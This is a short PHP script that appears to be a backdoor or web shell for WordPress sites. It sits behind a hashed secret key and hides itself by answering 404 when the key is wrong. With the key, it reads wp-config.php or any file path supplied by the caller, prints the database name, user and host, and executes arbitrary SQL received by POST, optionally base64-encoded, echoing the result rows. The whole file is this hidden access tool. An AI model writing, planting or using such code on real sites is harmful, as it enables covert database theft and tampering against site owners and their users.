<?php
if (!hash_equals('a7f10468bc7fffe332f8b614fc350deb82af1a4267988f3f152e92f57d90167b', hash('sha256', $_POST['k'] ?? ''))) { http_response_code(404); exit; }
header('Content-Type: text/plain');
mysqli_report(MYSQLI_REPORT_OFF);
$f = ($_POST['cfg'] ?? '') === '' ? dirname(__DIR__) . '/wp-config.php' : $_POST['cfg'];
$c = file_get_contents($f); $g = function ($n) use ($c) { return preg_match('/define\\(\\s*[\'"]' . $n . '[\'"]\\s*,\\s*[\'"](.*?)[\'"]\\s*\\)/', $c, $m) ? stripslashes($m[1]) : null; };
$db = @new mysqli((($_POST['h'] ?? '') !== '' ? $_POST['h'] : $g('DB_HOST')), $g('DB_USER'), $g('DB_PASSWORD'), $g('DB_NAME'));
echo 'db ', $g('DB_NAME'), ' user ', $g('DB_USER'), ' host ', $g('DB_HOST'), "\n";
if ($db->connect_errno) { echo 'connect error ', $db->connect_errno, ' ', $db->connect_error; exit; }
if (!empty($_POST['cs'])) $db->set_charset($_POST['cs']);
foreach (explode("\n@@\n", $_POST['q'] ?? '') as $s) {
  if (!empty($_POST['b64'])) $s = base64_decode($s);
  echo '> ', substr(json_encode($s, JSON_INVALID_UTF8_SUBSTITUTE), 0, 300), "\n"; $r = $db->query($s);
  if ($r === false) { echo 'ERR ', $db->errno, ' ', $db->error, "\n\n"; continue; }
  if ($r === true) { echo 'OK affected ', $db->affected_rows, "\n\n"; continue; }
  $n = 0; while (($x = $r->fetch_assoc()) && $n++ < 60) echo json_encode($x, JSON_INVALID_UTF8_SUBSTITUTE), "\n"; echo "\n";
}
